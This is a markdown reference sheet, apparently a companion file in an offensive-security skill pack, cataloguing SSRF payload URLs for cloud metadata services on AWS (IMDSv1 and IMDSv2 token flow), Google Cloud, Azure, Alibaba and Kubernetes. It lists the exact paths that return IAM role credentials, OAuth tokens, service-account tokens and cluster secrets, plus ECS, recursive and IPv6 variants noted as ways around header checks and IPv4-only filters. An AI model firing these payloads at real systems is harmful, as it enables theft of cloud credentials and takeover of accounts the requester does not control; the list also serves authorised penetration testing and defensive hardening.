# SSRF — Cloud Metadata Endpoints

> Companion to [SKILL.md](../SKILL.md). Full endpoint catalogs and IMDSv2 token flow. Extended metadata (ECS, GCP recursive, IPv6 variants) lives in [SCENARIOS.md](../SCENARIOS.md) section 7.

## AWS EC2 IMDSv1 (no auth required — critical)
```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
http://169.254.169.254/latest/user-data
http://169.254.169.254/latest/meta-data/hostname
http://169.254.169.254/latest/meta-data/public-keys/0/openssh-key
```

## AWS IMDSv2 (token required — but check if SSRF can GET the token)
```
Step 1: PUT http://169.254.169.254/latest/api/token
        Header: X-aws-ec2-metadata-token-ttl-seconds: 21600
Step 2: GET http://169.254.169.254/latest/meta-data/
        Header: X-aws-ec2-metadata-token: TOKEN
```
**If SSRF supports custom headers → full IMDSv2 bypass**.

## Google Cloud
```
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
Headers: Metadata-Flavor: Google
```

## Azure
```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
Headers: Metadata: true
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2021-02-01&resource=https://management.azure.com/
```

## Alibaba Cloud
```
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/
```

## Kubernetes Service Account
```
file:///var/run/secrets/kubernetes.io/serviceaccount/token
file:///var/run/secrets/kubernetes.io/serviceaccount/ca.crt
http://kubernetes.default.svc/api/v1/namespaces/default/secrets
```

## Extended endpoints (see SCENARIOS.md section 7)

- AWS ECS container: `http://169.254.170.2/v2/credentials` (task IAM role)
- GCP recursive: `http://metadata.google.internal/computeMetadata/v1/?recursive=true` (all metadata in one request)
- GCP legacy v1beta1: may bypass `Metadata-Flavor` header requirement
- Azure identity OAuth2 token for management plane
- Alibaba RAM role credentials endpoint
- Kubernetes API via `https://kubernetes.default.svc/...` and `kubectl proxy` on `127.0.0.1:8001`
- IPv6 metadata variants: `http://[::ffff:169.254.169.254]/`, `http://[fd00:ec2::254]/` (may bypass IPv4-only filters)
